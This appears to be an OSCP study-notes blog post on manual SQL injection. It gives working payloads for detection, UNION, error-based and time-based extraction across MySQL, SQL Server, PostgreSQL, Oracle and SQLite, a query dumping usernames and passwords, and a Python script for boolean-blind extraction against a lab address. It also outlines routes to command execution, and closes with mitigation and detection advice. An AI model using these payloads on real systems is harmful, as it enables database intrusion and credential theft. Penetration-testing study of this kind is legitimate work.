---
lang: en
title: "SQL injection by hand, from detection to data"
date: 2026-12-27 09:10:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, sqli, databases]
description: "Detect, identify the database, choose UNION, error or blind extraction, and know when a query can lead to command execution."
---

## When to use this

On any input that may end up in a query: URL and form parameters, but also cookies, headers that get logged, and JSON fields. Doing it by hand shows what the query looks like, which is what you need when a tool finds nothing.

## Quick commands

Detection. Compare the answers, their length and their time:

```text
'
' AND 1=1-- -
' AND 1=2-- -
' AND SLEEP(5)-- -
'; WAITFOR DELAY '0:0:5'-- -
' AND 1=(SELECT 1 FROM pg_sleep(5))-- -
```

`1=1` and `1=2` giving different pages is a better proof than an error message.

When results are displayed, count the columns, then find the one that appears on the page:

```text
' ORDER BY 3-- -
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT NULL,'mark',NULL-- -
' UNION SELECT NULL,version(),NULL-- -
```

Then list tables, columns and data. MySQL and MariaDB:

```text
' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT NULL,GROUP_CONCAT(username,':',password),NULL FROM users-- -
```

## How it works

### Identify the database first

| Database | Version | Concatenation | Tables |
|---|---|---|---|
| MySQL, MariaDB | `@@version` | `CONCAT(a,b)` | `information_schema.tables` |
| SQL Server | `@@version` | `a+b` | `information_schema.tables` |
| PostgreSQL | `version()` | `a||b` | `information_schema.tables` |
| Oracle | `banner` in `v$version` | `a||b` | `all_tables` |
| SQLite | `sqlite_version()` | `a||b` | `sqlite_master` |

Oracle needs a table in every `SELECT`: add `FROM dual`.

### Choose the extraction

- **UNION** when the page shows query results. The number of columns must match, and so must the types: keep `NULL` everywhere except in the text column.
- **Errors** when the page shows database errors but no results. The value comes out inside the message. In order, MySQL, SQL Server and PostgreSQL:

```text
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT version()) AS int)-- -
```

- **Boolean** when only a detail of the page changes. This script finds each character with seven questions instead of trying the whole alphabet. Adapt the URL, the quote and the text that marks a true answer:

```python
import requests

URL = "http://10.10.10.10/item.php"
QUERY = "SELECT database()"

def is_true(condition):
    r = requests.get(URL, params={"id": f"1' AND ({condition})-- -"})
    return "In stock" in r.text

out = ""
while True:
    low, high = 0, 127
    while low < high:
        mid = (low + high) // 2
        if is_true(f"ASCII(SUBSTRING(({QUERY}),{len(out)+1},1))>{mid}"):
            low = mid + 1
        else:
            high = mid
    if low == 0:
        break
    out += chr(low)
    print(out)
```

- **Time** when nothing changes at all. Same logic, with a delay as the answer. Keep it for last: it is slow and sensitive to the network.

### From the query to the system

It depends on the rights of the database account, not on the injection itself:

- **MySQL**: reading and writing files needs the `FILE` privilege and a permissive `secure_file_priv`. Writing also needs a web folder that the database account can modify.
- **SQL Server**: `xp_cmdshell` needs `sysadmin`. See [the note on SQL Server](/posts/mssql-from-login-to-command-execution/).
- **PostgreSQL**: `COPY ... FROM PROGRAM` needs a superuser or the `pg_execute_server_program` role.

The most common result remains simpler: password hashes, then the same password on another service.

## Common mistakes

- **`--` without a space.** MySQL requires one, and URLs drop trailing spaces. `-- -` avoids both problems.
- **`OR 1=1` anywhere.** In an `UPDATE` or a `DELETE`, it touches every row. Prefer `AND` for detection.
- **Adding a quote to a numeric parameter.** `id=1 AND 1=2` needs none.
- **Testing only the visible parameter.** A value stored now can be injected later, on another page.

## Detection and mitigation

- Use parameterized queries everywhere. For table or column names, which cannot be parameters, use a list of allowed values.
- Give the application account only the rights it needs: no `FILE`, no `sysadmin`, no superuser.
- Log database errors, and show the user a generic page.
- Watch for bursts of SQL errors, `information_schema` in application queries, and requests with a regular delay.

## References

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [PortSwigger: SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
